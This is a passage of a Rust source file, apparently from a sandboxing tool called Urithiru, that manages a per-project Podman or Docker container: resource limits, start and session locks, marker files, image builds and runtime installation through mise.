    pub jobs: u32,
}

impl Resources {
    /// From the options and podman's `(memory in bytes, CPUs)`, when known.
    pub fn plan(options: &ContainerOptions, podman: Option<(u64, u32)>) -> Resources {
        let podman_mb = podman.map(|(bytes, _)| bytes / (1024 * 1024)).filter(|&mb| mb > 0);
        let memory_mb = match parse_size_mb(&options.memory) {
            Some(mb) => mb,
            None => podman_mb
                .map(|mb| ((mb as f64 * AUTO_MEMORY_SHARE) as u64).max(512))
                .unwrap_or(FALLBACK_MEMORY_MB),
        };
        let podman_cpus = podman.map(|(_, c)| c).filter(|&c| c > 0).unwrap_or(2);
        let cpus = options
            .cpus
            .as_deref()
            .and_then(|c| c.trim().parse::<f64>().ok())
            .map(|c| (c.ceil() as u32).clamp(1, podman_cpus))
            .unwrap_or(podman_cpus);
        let jobs = ((memory_mb / MB_PER_JOB) as u32).clamp(1, cpus);
        Resources { memory_mb, cpus, jobs }
    }

    /// Environment variables that keep builds to `jobs` at once. Tools
    /// otherwise start one job per CPU they see, whatever the memory limit.
    pub fn job_env(&self) -> Vec<String> {
        let n = self.jobs;
        vec![
            format!("CARGO_BUILD_JOBS={n}"),
            format!("MAKEFLAGS=-j{n}"),
            format!("CMAKE_BUILD_PARALLEL_LEVEL={n}"),
        ]
    }

    /// `2.8 GB`, or `512 MB` under a GB.
    pub fn memory_text(&self) -> String {
        if self.memory_mb < 1024 {
            format!("{} MB", self.memory_mb)
        } else {
            format!("{:.1} GB", self.memory_mb as f64 / 1024.0)
        }
    }

    /// `1 build job`, `3 build jobs`.
    pub fn jobs_text(&self) -> String {
        if self.jobs == 1 { "1 build job".into() } else { format!("{} build jobs", self.jobs) }
    }
}

/// `"4g"`, `"512m"`, `"2048"` (bytes, as podman reads a bare number) to MB.
/// None for `"auto"` or anything else.
fn parse_size_mb(s: &str) -> Option<u64> {
    let s = s.trim().to_ascii_lowercase();
    let s = s.strip_suffix('b').filter(|r| r.ends_with(['k', 'm', 'g'])).unwrap_or(&s);
    let (num, scale) = match s.chars().last()? {
        'g' => (&s[..s.len() - 1], 1024.0),
        'm' => (&s[..s.len() - 1], 1.0),
        'k' => (&s[..s.len() - 1], 1.0 / 1024.0),
        c if c.is_ascii_digit() => (s, 1.0 / (1024.0 * 1024.0)),
        _ => return None,
    };
    let n: f64 = num.trim().parse().ok().filter(|n: &f64| *n > 0.0)?;
    Some(((n * scale) as u64).max(1))
}

impl ContainerOptions {
    /// Recorded as a label on the container, to tell when it must be
    /// recreated. It holds the memory worked out, so resizing podman's VM
    /// resizes an `"auto"` container too.
    fn label(&self, res: &Resources) -> String {
        format!(
            "memory={}m;cpus={};network={}",
            res.memory_mb,
            self.cpus.as_deref().unwrap_or(""),
            self.network.as_deref().unwrap_or("")
        )
    }
}

/// What `exec_argv` returns: stdout as bytes (file contents need not be
/// UTF-8), stderr as text.
#[derive(Debug, Clone)]
pub struct RawOutput {
    pub stdout: Vec<u8>,
    pub stderr: String,
    pub code: Option<i32>,
}

impl RawOutput {
    pub fn success(&self) -> bool {
        self.code == Some(0)
    }
}

/// What the marker file says: the engine (absent in markers from before
/// Urithiru recorded it) and the container id.
fn read_marker(path: &Path) -> Option<(Option<Engine>, String)> {
    let text = std::fs::read_to_string(path).ok()?;
    let mut words = text.split_whitespace();
    let first = words.next()?;
    match words.next() {
        Some(id) => Some((Engine::parse(first), id.to_string())),
        None => Some((None, first.to_string())),
    }
}

/// Write `<engine> <id>` to `path` atomically: a temporary file in the same
/// directory, then a rename, so a reader (or a crash) never sees half of it.
fn write_marker_atomically(path: &Path, engine: Engine, id: &str) -> std::io::Result<()> {
    let dir = path.parent().unwrap_or(Path::new("."));
    std::fs::create_dir_all(dir)?;
    let tmp = dir.join(format!(
        ".{}.{}.tmp",
        path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default(),
        std::process::id()
    ));
    std::fs::write(&tmp, format!("{engine} {id}\n"))?;
    std::fs::rename(&tmp, path)
}

/// The start lock, held while it lives.
struct StartLock(#[allow(dead_code)] std::fs::File);

impl Drop for StartLock {
    fn drop(&mut self) {
        report(|| Step::LockRelease);
    }
}

/// `<marker><suffix>`, the start and session lock files beside the marker.
fn beside(marker: &Path, suffix: &str) -> PathBuf {
    let mut p = marker.as_os_str().to_owned();
    p.push(suffix);
    PathBuf::from(p)
}

fn open_lock_file(path: &Path) -> std::io::Result<std::fs::File> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    std::fs::OpenOptions::new().create(true).truncate(false).read(true).write(true).open(path)
}

impl Container {
    /// The container for `project_dir`, shaped by `profile`. The path is
    /// canonicalised so the name is stable however the directory was
    /// reached.
    /// The project's `urithiru.toml` packages are added to the profile's.
    pub fn new(project_dir: &Path, profile: Profile) -> Self {
        let dir = project_dir
            .canonicalize()
            .unwrap_or_else(|_| project_dir.to_path_buf());
        let mut profile = profile;
        let spec_error = match env::read_spec(&dir) {
            Ok(pkgs) => {
                profile.packages.extend(pkgs);
                None
            }
            Err(e) => Some(e),
        };
        Container {
            spec_error,
            name: name_for(&profile.name_prefix, &dir),
            profile: std::sync::Arc::new(profile),
            project_dir: dir,
            engine: None,
            bin: None,
            selinux: None,
            workdir: WORKDIR.to_string(),
            options: ContainerOptions::default(),
            lifecycle: Default::default(),
            session: Default::default(),
            resources: Default::default(),
            host_user: Default::default(),
            oom_seen: std::sync::Arc::new(std::sync::atomic::AtomicU64::new(u64::MAX)),
        }
    }

    /// Start the container with these limits and network.
    pub fn with_options(mut self, options: ContainerOptions) -> Self {
        self.options = options;
        self.resources = Default::default();
        self.host_user = Default::default();
        self
    }

    /// The memory, CPUs and build jobs the container gets. Asks the engine
    /// for its memory and CPUs the first time.
    pub fn resources(&self) -> Resources {
        *self.resources.get_or_init(|| Resources::plan(&self.options, self.engine_capacity()))
    }

    /// The engine's memory in bytes and CPUs: its VM's on macOS and
    /// Windows, the host's on Linux.
    fn engine_capacity(&self) -> Option<(u64, u32)> {
        let out = self
            .cmd()
            .args(["info", "--format", self.engine().capacity_format()])
            .output()
            .ok()?;
        if !out.status.success() {
            return None;
        }
        let text = String::from_utf8_lossy(&out.stdout);
        let mut parts = text.split_whitespace();
        let mem = parts.next()?.parse().ok()?;
        let cpus = parts.next()?.parse().ok()?;
        Some((mem, cpus))
    }

    pub fn options(&self) -> &ContainerOptions {
        &self.options
    }

    /// Whether the running container was started with other options. One
    /// from before options were recorded counts as having the defaults.
    fn options_changed(&self) -> bool {
        let Ok(out) = self
            .cmd()
            .args(["inspect", "--format", &format!("{{{{index .Config.Labels \"{}\"}}}}", self.profile.options_label), &self.name])
            .output()
        else {
            return false;
        };
        if !out.status.success() {
            return false;
        }
        let label = String::from_utf8_lossy(&out.stdout).trim().to_string();
        // One from before options were recorded had a 2g limit.
        let label = if label.is_empty() || label == "<no value>" {
            "memory=2048m;cpus=;network=".to_string()
        } else {
            label
        };
        label != self.container_label(&self.image())
    }

    /// Treat `dir` as the in-container project path. Tests pair this with a
    /// stand-in podman that runs commands on the host.
    pub fn with_workdir(mut self, dir: impl Into<String>) -> Self {
        self.workdir = dir.into();
        self
    }

    /// The project's path inside the container (`/workspace`).
    pub fn workdir(&self) -> &str {
        &self.workdir
    }

    /// `path` inside the container: relative paths are under `workdir`.
    pub fn resolve(&self, path: &str) -> String {
        let path = path.trim();
        if path.starts_with('/') {
            path.to_string()
        } else {
            let rel = path.trim_start_matches("./");
            if rel.is_empty() || rel == "." {
                self.workdir.clone()
            } else {
                format!("{}/{}", self.workdir.trim_end_matches('/'), rel)
            }
        }
    }

    /// Use this engine instead of detecting one.
    pub fn with_engine(mut self, engine: Engine) -> Self {
        self.engine = Some(engine);
        self
    }

    /// Use this engine through a command other than the one on `PATH`
    /// (tests use a stand-in script).
    pub fn with_engine_binary(mut self, engine: Engine, bin: impl Into<PathBuf>) -> Self {
        self.engine = Some(engine);
        self.bin = Some(bin.into());
        self
    }

    /// Podman through a command other than the one on `PATH`.
    pub fn with_podman(self, bin: impl Into<PathBuf>) -> Self {
        self.with_engine_binary(Engine::Podman, bin)
    }

    /// Relabel mounts for SELinux, or not, instead of checking this machine
    /// (for an engine on another host).
    pub fn with_selinux(mut self, on: bool) -> Self {
        self.selinux = Some(on);
        self
    }

    fn selinux(&self) -> bool {
        self.selinux.unwrap_or_else(selinux_enforcing)
    }

    /// The engine commands go to.
    pub fn engine(&self) -> Engine {
        self.engine.unwrap_or_else(Engine::detect)
    }

    /// A warning when the engine is rootful Docker on Linux, where root in
    /// the container is root on the host: files the agent writes in the
    /// project are owned by root, and escaping the container gives root.
    /// Rootless Podman and Docker map root to your own user instead, and
    /// Docker Desktop and OrbStack run containers in a VM.
    pub fn engine_warning(&self) -> Option<String> {
        if !self.rootful_docker() {
            return None;
        }
        Some(if self.host_user().is_some() {
            "Docker is running as root. Commands run as your own user, so files in the project \
             stay yours, but the container is a weaker sandbox (escaping it gives root on this \
             machine). Rootless Docker or Podman avoid that."
                .to_string()
        } else {
            "Docker is running as root, so files the agent creates in the project will be \
             owned by root, and the container is a weaker sandbox (escaping it gives root on \
             this machine). Rootless Docker or Podman avoid both."
                .to_string()
        })
    }

    /// Rootful Docker on Linux: the one setup where root in the container is
    /// root on the host and files keep their in-container owner.
    fn rootful_docker(&self) -> bool {
        if !cfg!(target_os = "linux") || self.engine() != Engine::Docker {
            return false;
        }
        let Ok(out) = self.cmd().args(["info", "--format", "{{.SecurityOptions}}"]).output() else {
            return false;
        };
        out.status.success() && !String::from_utf8_lossy(&out.stdout).contains("rootless")
    }

    /// The `(uid, gid)` commands run as, or `None` for root (see [`RunAs`]).
    pub fn host_user(&self) -> Option<(u32, u32)> {
        *self.host_user.get_or_init(|| match self.options.run_as {
            RunAs::Root => None,
            RunAs::HostUser => project_owner(&self.project_dir),
            RunAs::Auto => {
                if self.rootful_docker() {
                    project_owner(&self.project_dir)
                } else {
                    None
                }
            }
        })
    }

    /// The label recorded on the container: the options, the user, and a
    /// hash of everything else the container was created with (image,
    /// mounts, environment). A difference in any of them recreates it.
    fn container_label(&self, image: &str) -> String {
        let p = &self.profile;
        let mut parts: Vec<String> = vec!["container".into(), image.into(), KEEPALIVE.join(" ")];
        let selinux = self.selinux();
        parts.extend(p.mounts.iter().map(|m| m.arg(selinux)));
        // The project's own relabel; only when on, so other hosts keep the
        // labels their containers already have.
        if selinux {
            parts.push("project:z".into());
        }
        if self.runtimes_enabled() {
            parts.push(format!("runtimes:{}", runtimes::MISE_VOLUME));
        }
        if let Some(dc) = p.active_devcontainer() {
            parts.push(format!("devcontainer:{}", dc.fingerprint));
        }
        parts.extend(p.env.iter().cloned());
        let refs: Vec<&str> = parts.iter().map(String::as_str).collect();
        let user = match self.host_user() {
            Some((u, g)) => format!("{u}:{g}"),
            None => "root".into(),
        };
        format!("{};user={user};spec={}", self.options.label(&self.resources()), input_hash(&refs))
    }

    fn runtimes_enabled(&self) -> bool {
        self.profile.runtimes
            && self.profile.base_image.is_none()
            && self.profile.image_override.is_none()
            && self.profile.active_devcontainer().is_none()
    }

    /// The host-side note of this project's last usage record.
    fn runtimes_record_path(&self) -> PathBuf {
        let mut p = self.profile.marker.clone().into_os_string();
        p.push(".runtimes");
        PathBuf::from(p)
    }

    /// The runtimes the project declares, as mise specs, read in its own
    /// container (offline) plus its `go.mod` on the host.
    pub fn declared_runtimes(&self) -> Vec<String> {
        let json = self
            .exec_sync("mise ls --current --json 2>/dev/null")
            .map(|o| o.stdout)
            .unwrap_or_default();
        let go_mod = std::fs::read_to_string(self.project_dir.join("go.mod")).ok();
        runtimes::project_specs(&json, go_mod.as_deref())
    }

    /// Which of `specs` the shared volume doesn't have, asked offline in the
    /// container.
    fn missing_runtimes(&self, specs: &[String]) -> Vec<String> {
        if specs.is_empty() {
            return Vec::new();
        }
        let check = format!("bash -c {} check {}", shell_quote(runtimes::CHECK_SCRIPT), specs.iter().map(|s| shell_quote(s)).collect::<Vec<_>>().join(" "));
        match self.exec_sync(&check) {
            Ok(out) => runtimes::parse_missing(&out.stdout),
            Err(_) => specs.to_vec(),
        }
    }

    /// Install what the project declares and the shared volume lacks, and
    /// keep the project's usage record fresh. Problems are reported through
    /// `progress`, not returned: the container works without them.
    pub fn sync_runtimes(&self, progress: &dyn Fn(&str)) -> Option<InstallReport> {
        self.apply_go_mod();
        let specs = self.declared_runtimes();
        if specs.is_empty() {
            return None;
        }
        let missing = self.missing_runtimes(&specs);
        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0);
        let record = std::fs::read_to_string(self.runtimes_record_path()).ok();
        if !runtimes::needs_installer(&specs, &missing, record.as_deref(), now) {
            return None;
        }
        let offline = self.options.network.as_deref() == Some("none");
        if offline && !missing.is_empty() {
            progress(&format!(
                "The project declares {} but the network is off, so they can't be installed.",
                missing.join(", ")
            ));
            return None;
        }
        if !missing.is_empty() {
            progress(&format!("Installing {} (shared by every project)...", missing.join(", ")));
        }
        let out = match self.run_installer(&specs, offline) {
            Ok(out) => out,
            Err(e) => {
                progress(&format!("Installing runtimes failed: {e}"));
                return None;
            }
        };
        let report = runtimes::parse_install(&out);
        for (spec, why) in &report.skipped {
            progress(&format!("Not installing {spec}: {why}."));
        }
        for (spec, why) in &report.failed {
            progress(&format!("Installing {spec} failed: {why}"));
        }
        if report.failed.is_empty() {
            let _ = std::fs::write(self.runtimes_record_path(), runtimes::record(&specs, now));
        }
        Some(report)
    }

    /// mise doesn't read `go.mod`, so its Go version goes into mise's
    /// system config, the lowest layer: a project's own `mise.toml` or
    /// `.go-version` still wins. Rewritten (or removed) on every start.
    fn apply_go_mod(&self) {
        let go_mod = std::fs::read_to_string(self.project_dir.join("go.mod")).ok();
        let script = runtimes::system_config_script(go_mod.as_deref().and_then(runtimes::go_mod_version).as_deref());
        let _ = self.cmd().args(["exec", "--user", "0", &self.name, "/bin/sh", "-c", &script]).output();
    }

    /// Run the installer container with `specs`. It mounts the volume
    /// read-write, never the project, and runs as root.
    fn run_installer(&self, specs: &[String], offline: bool) -> anyhow::Result<String> {
        let base = self.installer_image()?;
        let mut cmd = self.cmd();
        cmd.args(["run", "--rm", "--user", "0", "--workdir", "/"])
            .args(["-v", &format!("{}:{}", runtimes::MISE_VOLUME, runtimes::MISE_DIR)])
            .args(["-e", "MISE_OFFLINE=0", "-e", "MISE_TRUSTED_CONFIG_PATHS=", "-e", "MISE_YES=1"])
            .args(["-e", &format!("URITHIRU_PROJECT={}", self.name)]);
        if offline {
            cmd.arg("--network=none");
        }
        cmd.args([&base, "bash", "-c", runtimes::INSTALL_SCRIPT, "installer"]).args(specs);
        let out = cmd.stdin(Stdio::null()).output()?;
        if !out.status.success() {
            anyhow::bail!("{}", String::from_utf8_lossy(&out.stderr).trim());
        }
        Ok(String::from_utf8_lossy(&out.stdout).into_owned())
    }

    /// Urithiru's base image, which the installer runs from, built if its
    /// tag is gone.
    fn installer_image(&self) -> anyhow::Result<String> {
        let arch = self.arch();
        let tag = base_tag(&arch);
        if !self.image_exists(&tag) {
            self.build_one(&ImageStep { tag: tag.clone(), containerfile: BASE_CONTAINERFILE.to_string(), build: StepBuild::Text }, &|_| {})?;
        }
        Ok(tag)
    }

    /// Remove runtimes no project has used in [`runtimes::USAGE_DAYS`] days.
    /// With `dry_run`, only report them. Returns the install directories
    /// removed (or that would be).
    pub fn prune_runtimes(&self, dry_run: bool) -> anyhow::Result<Vec<String>> {
        let base = self.installer_image()?;
        let out = self
            .cmd()
            .args(["run", "--rm", "--user", "0", "--network=none", "--workdir", "/"])
            .args(["-v", &format!("{}:{}", runtimes::MISE_VOLUME, runtimes::MISE_DIR)])
            .args(["-e", &format!("DAYS={}", runtimes::USAGE_DAYS), "-e", &format!("DRY={}", u8::from(dry_run))])
            .args([&base, "bash", "-c", runtimes::PRUNE_SCRIPT])
            .stdin(Stdio::null())
            .output()?;
        if !out.status.success() {
            anyhow::bail!("pruning runtimes failed: {}", String::from_utf8_lossy(&out.stderr).trim());
        }
        Ok(String::from_utf8_lossy(&out.stdout)
            .lines()
            .filter_map(|l| l.strip_prefix("remove "))
            .map(str::to_string)
            .collect())
    }

    /// As root, ready the host user's account in a started container.
    fn setup_host_user(&self) {
        if let Some((uid, gid)) = self.host_user() {
            let _ = self
                .cmd()
                .args(["exec", "--user", "0", &self.name, "/bin/sh", "-c", &host_user_setup_script(uid, gid)])
                .output();
        }
    }

    fn bin(&self) -> PathBuf {
        self.bin.clone().unwrap_or_else(|| self.engine().binary().into())
    }

    pub fn name(&self) -> &str {
        &self.name
    }

    pub fn project_dir(&self) -> &Path {
        &self.project_dir
    }

    pub fn profile(&self) -> &Profile {
        &self.profile
    }

    /// An engine command. Every engine call is made through this or
    /// `async_cmd`, so none of their children keep another's pipe (see
    /// `spawn`).
    fn cmd(&self) -> Command {
        let mut c = Command::new(self.bin());
        spawn::close_inherited(&mut c);
        c
    }

    fn async_cmd(&self) -> tokio::process::Command {
        let mut c = tokio::process::Command::new(self.bin());
        spawn::close_inherited_async(&mut c);
        c
    }

    // -----------------------------------------------------------------------
    // State queries
    // -----------------------------------------------------------------------

    /// Take the start lock: exclusive, across processes, for a whole start
    /// (the model's `lk`). Blocks while another start runs.
    fn start_lock(&self) -> anyhow::Result<StartLock> {
        let f = open_lock_file(&beside(&self.profile.marker, ".lock"))?;
        report(|| Step::LockWait);
        f.lock().map_err(|e| anyhow::anyhow!("taking the start lock: {e}"))?;
        report(|| Step::LockGot);
        Ok(StartLock(f))
    }

    /// Whether another client holds the session lock: some session is open.
    /// This client's own session is closed first, by the start.
    fn others_in_session(&self) -> anyhow::Result<bool> {
        let f = open_lock_file(&beside(&self.profile.marker, ".session"))?;
        match f.try_lock() {
            Ok(()) => {
                report(|| Step::Probe(false));
                Ok(false)
            }
            Err(std::fs::TryLockError::WouldBlock) => {
                report(|| Step::Probe(true));
                Ok(true)
            }
            Err(std::fs::TryLockError::Error(e)) => anyhow::bail!("checking for other sessions: {e}"),
        }
    }

    fn open_session(&self) -> anyhow::Result<()> {
        let f = open_lock_file(&beside(&self.profile.marker, ".session"))?;
        f.lock_shared().map_err(|e| anyhow::anyhow!("taking the session lock: {e}"))?;
        *self.session.lock().unwrap_or_else(|e| e.into_inner()) = Some(f);
        report(|| Step::SessionOpen);
        Ok(())
    }

    fn close_session(&self) {
        self.session.lock().unwrap_or_else(|e| e.into_inner()).take();
        report(|| Step::SessionClose);
    }

    fn inspect_id(&self) -> anyhow::Result<String> {
        let out = self
            .cmd()
            .args(["inspect", "--format", "{{.Id}}", &self.name])
            .output()?;
        if out.status.success() {
            Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
        } else {
            anyhow::bail!("{} inspect failed: {}", self.engine(), String::from_utf8_lossy(&out.stderr))
        }
    }

    /// Whether the container is running.
    pub fn alive(&self) -> bool {
        match self
            .cmd()
            .args(["inspect", "-f", "{{.State.Running}}", &self.name])
            .output()
        {
            Ok(o) => String::from_utf8_lossy(&o.stdout).trim().contains("true"),
            Err(_) => false,
        }
    }

    fn image_exists(&self, tag: &str) -> bool {
        matches!(
            self.cmd().args(["image", "inspect", "--format", "{{.Id}}", tag]).output(),
            Ok(o) if o.status.success()
        )
    }

    /// The architecture the engine runs containers on, as Debian names it.
    /// Falls back to this machine's when the engine can't say.
    pub fn arch(&self) -> String {
        let reported = self
            .cmd()
            .args(["info", "--format", self.engine().arch_format()])
            .output()
            .ok()
            .filter(|o| o.status.success())
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
            .filter(|a| !a.is_empty() && a != "<no value>");
        normalize_arch(&reported.unwrap_or_else(|| std::env::consts::ARCH.to_string()))
    }

    /// The image this container runs from (built or not).
    pub fn image(&self) -> String {
        image_plan(&self.profile, &self.arch()).0
    }

    /// Build whatever of the profile's image is missing, and return its tag.
    /// Images that exist are reused: their tags name their inputs.
    pub fn build_image(&self, progress: &dyn Fn(&str)) -> anyhow::Result<String> {
        check_packages(&self.profile.packages).map_err(anyhow::Error::msg)?;
        let (image, steps) = image_plan(&self.profile, &self.arch());
        for step in steps {
            if self.image_exists(&step.tag) {
                continue;
            }
            if self.options.network.as_deref() == Some("none") {
                anyhow::bail!(
                    "the {} image has to be built, which needs the network, but the container's \
                     network is \"none\". Start once with the network on, then turn it back off \
                     (the image is kept).",
                    step.tag
                );
            }
            progress(&format!("Building the {} image (once; later starts reuse it)...", step.tag));
            self.build_one(&step, progress)?;
        }
        Ok(image)
    }

    fn build_one(&self, step: &ImageStep, progress: &dyn Fn(&str)) -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        let mut cmd = self.cmd();
        cmd.arg("build").args(["-t", &step.tag]);
        match &step.build {
            StepBuild::Text => {
                let file = dir.path().join("Containerfile");
                std::fs::write(&file, &step.containerfile)?;
                cmd.arg("-f").arg(&file).arg(dir.path());
            }
            StepBuild::Dockerfile { file, context, args, target } => {
                cmd.arg("-f").arg(file);
                for (k, v) in args {
                    cmd.args(["--build-arg", &format!("{k}={v}")]);
                }
                if let Some(t) = target {
                    cmd.args(["--target", t]);
                }
                cmd.arg(context);
            }
            StepBuild::Features { base, features, dir: dc_dir } => {
                let fetched = devcontainer::fetch(features, dc_dir, dir.path()).map_err(anyhow::Error::msg)?;
                let (containerfile, notes) = devcontainer::features_containerfile(base, &fetched);
                for n in notes {
                    progress(&format!("devcontainer: {n}"));
                }
                let file = dir.path().join("Containerfile");
                std::fs::write(&file, containerfile)?;
                cmd.arg("-f").arg(&file).arg(dir.path());
            }
        }
        let out = cmd.stdin(Stdio::null()).output()?;
        if out.status.success() {
            return Ok(());
        }
        let log = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
        let lines: Vec<&str> = log.lines().collect();
        let tail = lines[lines.len().saturating_sub(30)..].join("\n");
        anyhow::bail!("building {} failed (exit {}):\n{tail}", step.tag, out.status.code().unwrap_or(-1))
    }

    /// `mountpoint -q /workspace` in the container, as a check result: a
    /// check that didn't run says nothing about the mount.
    fn workspace_mount_check(&self) -> urithiru_core::MountCheck {
        match self.cmd().args(["exec", &self.name, "mountpoint", "-q", WORKDIR]).output() {
            Ok(o) => urithiru_core::mount_check(o.status.code().unwrap_or(-1)),
            Err(_) => urithiru_core::MountCheck::ExecFailed,
        }
    }

    /// Run the engine for its effect. Its stdout (container ids, names) is
    /// discarded: a caller's stdout may carry an answer or protocol messages
    /// (an ACP agent's does), and a stray line would corrupt it. Its stderr
    /// goes into the error.
    fn run_engine(&self, args: &[&str]) -> anyhow::Result<()> {
        let out = self.cmd().args(args).stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::piped()).output()?;
        if out.status.success() {
            Ok(())
        } else {
            anyhow::bail!(
                "{} {} failed (exit {}): {}",
                self.engine(),
                args.first().copied().unwrap_or(""),
                out.status.code().unwrap_or(-1),
                String::from_utf8_lossy(&out.stderr).trim()
            )
        }
    }

    // -----------------------------------------------------------------------
    // Lifecycle
    // -----------------------------------------------------------------------

    /// Resume the container if the marker matches the live one, otherwise
    /// remove any stale one and cold-start. `fresh` also removes the baked
    /// image.
    pub fn start_or_resume(&self, fresh: bool, progress: &dyn Fn(&str)) -> anyhow::Result<()> {
        let _held = self.lifecycle.lock().unwrap_or_else(|e| e.into_inner());
        self.start_or_resume_locked(fresh, progress)
    }

    /// The lifecycle, as the Veil model's fixed design
    /// (`verification/veil/Model/Protocol.lean`) has it: under the start
    /// lock, read the marker and the live container, decide with
    /// [`urithiru_core::decide`], act, write the marker atomically, and open
    /// a session.
    fn start_or_resume_locked(&self, fresh: bool, progress: &dyn Fn(&str)) -> anyhow::Result<()> {
        use urithiru_core::{AfterResume, Decision, Marker, Observation};
        let _start = self.start_lock()?;
        // This client's own session ends here; it opens a new one below.
        self.close_session();

        let saved = if fresh {
            None
        } else {
            let saved = read_marker(&self.profile.marker);
            report(|| Step::MarkerRead(saved.clone()));
            saved
        };
        let live = self.inspect_id().ok();
        let marker = match &saved {
            None => Marker::Absent,
            Some((Some(engine), _)) if *engine != self.engine() => Marker::OtherEngine,
            // A marker from before engines were recorded counts as this
            // engine's, so upgrading doesn't recreate anyone's container.
            Some((_, id)) if live.as_deref() == Some(id.as_str()) => Marker::Mine,
            Some(_) => Marker::Stale,
        };
        let label_ok = marker == Marker::Mine && !self.options_changed();
        let others_in_session = self.others_in_session()?;
        let observation = Observation { fresh, marker, label_ok, others_in_session };
        let decision = urithiru_core::decide(observation);
        report(|| Step::Decide(observation, decision));

        match decision {
            Decision::RefuseFresh => anyhow::bail!(
                "another session is using {}, and a fresh start would remove it; close that session first",
                self.name
            ),
            Decision::RefuseOtherEngine => {
                let other = saved.and_then(|(e, _)| e).map(|e| e.to_string()).unwrap_or_default();
                anyhow::bail!(
                    "this project's container is on {other} and a session is using it; use {other}, or close that session first"
                )
            }
            Decision::RefuseBusy => anyhow::bail!(
                "a session is open on this project but its marker names no running container; try again once that session ends"
            ),
            Decision::Resume | Decision::Adopt => {
                if decision == Decision::Adopt {
                    progress(&format!(
                        "{} was created with another definition (options, user, image, mounts or environment), \
                         and another session is using it: using it as it is.",
                        self.name
                    ));
                } else {
                    progress("Resuming container...");
                }
                // A container that won't start can't be resumed, and the
                // mount check can't run in it (it would read as unchecked):
                // return the error rather than Ok with it stopped (P3).
                self.run_engine(&["start", &self.name])?;
                self.setup_host_user();
                self.run_after_start();
                if let Some(dc) = self.profile.active_devcontainer() {
                    self.run_lifecycle("postStartCommand", &dc.post_start, progress);
                }
                let check = self.workspace_mount_check();
                report(|| Step::MountCheck(check));
                match urithiru_core::after_resume(check) {
                    AfterResume::Keep => {}
                    AfterResume::KeepUnchecked => {
                        progress("Couldn't check the workspace mount (the engine didn't run the check); keeping the container.");
                    }
                    // The mount is really lost: recreating is P1's one
                    // exception, even with sessions open.
                    AfterResume::Recreate => {
                        progress("Workspace bind mount lost after warm start — rebuilding container...");
                        self.remove_container(false);
                        self.cold_start(progress)?;
                    }
                }
            }
            Decision::Recreate => {
                self.remove_legacy();
                self.remove_container(fresh);
                self.cold_start(progress)?;
            }
        }

        if self.runtimes_enabled() {
            self.sync_runtimes(progress);
        }
        // Kills from before this start aren't any command's.
        self.oom_seen.store(self.read_oom_kills().unwrap_or(u64::MAX), std::sync::atomic::Ordering::Relaxed);
        let id = self.inspect_id()?;
        write_marker_atomically(&self.profile.marker, self.engine(), &id)?;
        report(|| Step::MarkerWrite(self.engine(), id.clone()));
        self.open_session()
    }

    /// Restart the container if it has died. Returns true when it had to be
    /// restored.
    pub fn ensure(&self, progress: &dyn Fn(&str)) -> anyhow::Result<bool> {
        if self.alive() {
            return Ok(false);
        }
        let _held = self.lifecycle.lock().unwrap_or_else(|e| e.into_inner());
        // Another session may have brought it back while we waited.
        if self.alive() {
            return Ok(false);
        }
        progress("Container is gone — starting it again...");
        self.start_or_resume_locked(false, progress)?;
        progress("Container restored. Continuing.");
        Ok(true)
    }

    /// Remove the container; `hard` also removes the profile's image, so the
    /// next start builds it again. The image is shared by every project
    /// using the profile, so it is removed only if no container uses it:
    /// no `-f`, which on Podman would first remove other projects'
    /// containers (spec P11).
    /// End this client's session and remove the container only if no other
    /// client's session is open: what a client should do when it's done, in
    /// place of [`Container::remove`], so it doesn't take the container from
    /// another session on the same project (P1). Returns whether it removed
    /// it. Held under the start lock, so it can't race a start.
    pub fn remove_if_unused(&self) -> anyhow::Result<bool> {
        let _held = self.lifecycle.lock().unwrap_or_else(|e| e.into_inner());
        let _start = self.start_lock()?;
        self.close_session();
        if urithiru_core::leave_removes(self.others_in_session()?) {
            self.remove_container(false);
            Ok(true)
        } else {
            Ok(false)
        }
    }

    /// Remove the container (the caller's decision: not covered by P1) and
    /// end this client's session; `hard` also removes the profile's image if
    /// no container uses it.
    pub fn remove(&self, hard: bool) {
        self.close_session();
        self.remove_container(hard);
    }

    fn remove_container(&self, hard: bool) {
        let _ = self.cmd().args(["rm", "-f", &self.name]).output();
        if hard {
            let image = self.image();
            if self.profile.base_image.as_deref() != Some(image.as_str()) {
                let _ = self.cmd().args(["rmi", &image]).output();
            }
        }
    }

    /// Remove a container under the profile's legacy name, but only when
    /// its /workspace is this project.
    fn remove_legacy(&self) {
        let Some(legacy) = self.profile.legacy_name.as_deref() else {
            return;
        };
        let Ok(out) = self
            .cmd()
            .args([
                "inspect",
                "--format",
                "{{range .Mounts}}{{if eq .Destination \"/workspace\"}}{{.Source}}{{end}}{{end}}",
                legacy,
            ])
            .output()
        else {
            return;
        };
        use std::os::unix::ffi::OsStrExt;
        // The template prints the source and a newline; nothing else is
        // trimmed, so a path ending in a space stays itself.
        let source = out.stdout.strip_suffix(b"\n").unwrap_or(&out.stdout);
        let source = source.strip_suffix(b"\r").unwrap_or(source);
        if urithiru_core::legacy_removes(out.status.success(), source, self.project_dir.as_os_str().as_bytes()) {
            let _ = self.cmd().args(["rm", "-f", legacy]).output();
        }
    }

    /// The `run` arguments that start the container from `image`.
    fn run_args(&self, image: &str) -> Vec<String> {
        let p = &self.profile;
        let res = self.resources();
        let term_program = std::env::var("TERM_PROGRAM").unwrap_or_default();
        let mut args: Vec<String> = [
            "run", "-d", "--name", &self.name,
            "--label", &format!("{}={}", p.options_label, self.container_label(image)),
            &format!("--memory={}m", res.memory_mb),
            "-e", "TERM=xterm-256color",
            "-e", &format!("TERM_PROGRAM={term_program}"),
        ]
        .map(String::from)
        .into();
        for e in &p.env {
            args.extend(["-e".into(), e.clone()]);
        }
        for e in self.devcontainer_env(image) {
            args.extend(["-e".into(), e]);
        }
        // The project is the container's own directory: a shared label, since
        // sessions of several clients may share the container.
        let selinux = self.selinux();
